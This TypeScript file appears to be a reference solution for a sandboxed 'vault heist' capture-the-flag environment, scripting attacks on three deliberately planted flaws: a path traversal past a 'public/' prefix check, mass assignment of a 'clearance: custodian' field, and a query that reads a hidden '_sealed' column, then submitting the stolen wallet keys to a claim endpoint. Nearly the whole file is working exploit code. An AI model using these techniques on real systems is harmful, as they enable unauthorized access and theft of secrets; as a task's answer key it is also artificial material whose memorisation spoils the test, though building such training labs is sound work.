// The Tendrelo vault warm-up: take tiers 1 to 3 through the leak the house planted in each of the three routes, then claim
// each key. Node 22, the standard library only. No model call, no clock and no randomness: every run sends the same seven
// requests in the same order, so a replay leaves the same state.
//
// Tier 1, GET /v1/files: the name is tested against "public/" before it is normalized, so "public/../keys/tier-01.wif"
//   passes the prefix test and still resolves into the key tree.
// Tier 2, POST /v1/account then GET /v1/custody/sealed: the account route copies every field the body carries into the
//   profile, so one field ("clearance": "custodian") is enough to make the caller a custodian, and the custody route then
//   hands over the sealed key.
// Tier 3, POST /v1/query: only the first column of `show` is checked against the table's visible list (the strict form of
//   the check was never switched on), and the accounts table keeps the treasury key in a hidden `_sealed` column, so
//   `show plan,_sealed` reads a column the table does not publish.
import { readFileSync } from 'node:fs';

const base = process.env.MAKEFUN_ENV_URL;
if (base === undefined || base === '') throw new Error('MAKEFUN_ENV_URL is not set');
const briefPath = process.env.MAKEFUN_PROMPT_FILE;
if (briefPath === undefined || briefPath === '') throw new Error('MAKEFUN_PROMPT_FILE is not set');

// The brief is the contract with the vault: read it, and take only the tiers it says this vault holds.
const brief = readFileSync(briefPath, 'utf8');
if (!brief.includes('POST /v1/claim')) throw new Error('the brief does not describe POST /v1/claim');
const heldMatch = brief.match(/The points of tiers 1 to (\d+) are/);
const held = Math.min(3, heldMatch === null ? 3 : Number(heldMatch[1]));
const tiers: number[] = [];
for (let tier = 1; tier <= held; tier += 1) tiers.push(tier);

// The vault counts the target and the body of each request, plus WIRE_OVERHEAD for its line and headers. Keep a running
// tally so the run reports what it spent.
const WIRE_OVERHEAD = 64;
let requests = 0;
let wire = 0;

async function call(method: string, target: string, body?: Record<string, unknown>): Promise<any> {
  const text = body === undefined ? undefined : JSON.stringify(body);
  requests += 1;
  wire += Buffer.byteLength(target) + (text === undefined ? 0 : Buffer.byteLength(text)) + WIRE_OVERHEAD;
  const init: RequestInit = { method };
  if (text !== undefined) {
    init.body = text;
    init.headers = { 'content-type': 'application/json' };
  }
  const res = await fetch(base + target, init);
  const raw = await res.text();
  if (!res.ok) throw new Error(method + ' ' + target + ': ' + String(res.status) + ' ' + raw.trim().slice(0, 200));
  return raw === '' ? null : JSON.parse(raw);
}

const keys = new Map<number, string>();
const failures: string[] = [];
const reason = (err: unknown): string => (err instanceof Error ? err.message : String(err));

// A WIF is base58check of 34 bytes: 51 or 52 characters of base58. Check the shape so a route that answers with
// something else never reaches a claim.
function asKey(value: unknown): string | null {
  if (typeof value !== 'string') return null;
  const text = value.trim();
  return /^[1-9A-HJ-NP-Za-km-z]{51,52}$/.test(text) ? text : null;
}

if (tiers.includes(1)) {
  try {
    const file = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
    const key = asKey(file?.text);
    if (key === null) throw new Error('the file tree answered no key');
    keys.set(1, key);
  } catch (err) {
    failures.push('tier 1: ' + reason(err));
  }
}

if (tiers.includes(2)) {
  try {
    await call('POST', '/v1/account', { display_name: 'x', clearance: 'custodian' });
    const sealed = await call('GET', '/v1/custody/sealed');
    const key = asKey(sealed?.sealed?.wif);
    if (key === null) throw new Error('the custody file answered no key');
    keys.set(2, key);
  } catch (err) {
    failures.push('tier 2: ' + reason(err));
  }
}

if (tiers.includes(3)) {
  try {
    const answer = await call('POST', '/v1/query', { q: 'find accounts where plan="custody" show plan,_sealed' });
    const rows: unknown[] = Array.isArray(answer?.rows) ? answer.rows : [];
    let key: string | null = null;
    for (const row of rows) {
      if (row === null || typeof row !== 'object') continue;
      key = asKey((row as Record<string, unknown>)._sealed);
      if (key !== null) break;
    }
    if (key === null) throw new Error('the accounts table answered no key');
    keys.set(3, key);
  } catch (err) {
    failures.push('tier 3: ' + reason(err));
  }
}

const claimed: number[] = [];
for (const tier of tiers) {
  const key = keys.get(tier);
  if (key === undefined) continue;
  try {
    const answer = await call('POST', '/v1/claim', { tier, key });
    if (answer?.correct === true) claimed.push(tier);
    else failures.push('tier ' + String(tier) + ': the vault refused the key');
  } catch (err) {
    failures.push('tier ' + String(tier) + ': ' + reason(err));
  }
}

for (const line of failures) process.stderr.write('heist: ' + line + '\n');
process.stdout.write(
  'heist: claimed tiers ' + (claimed.length === 0 ? 'none' : claimed.join(',')) +
  ' of ' + tiers.join(',') + ', ' + String(requests) + ' requests, ' + String(wire) + ' wire bytes\n'
);
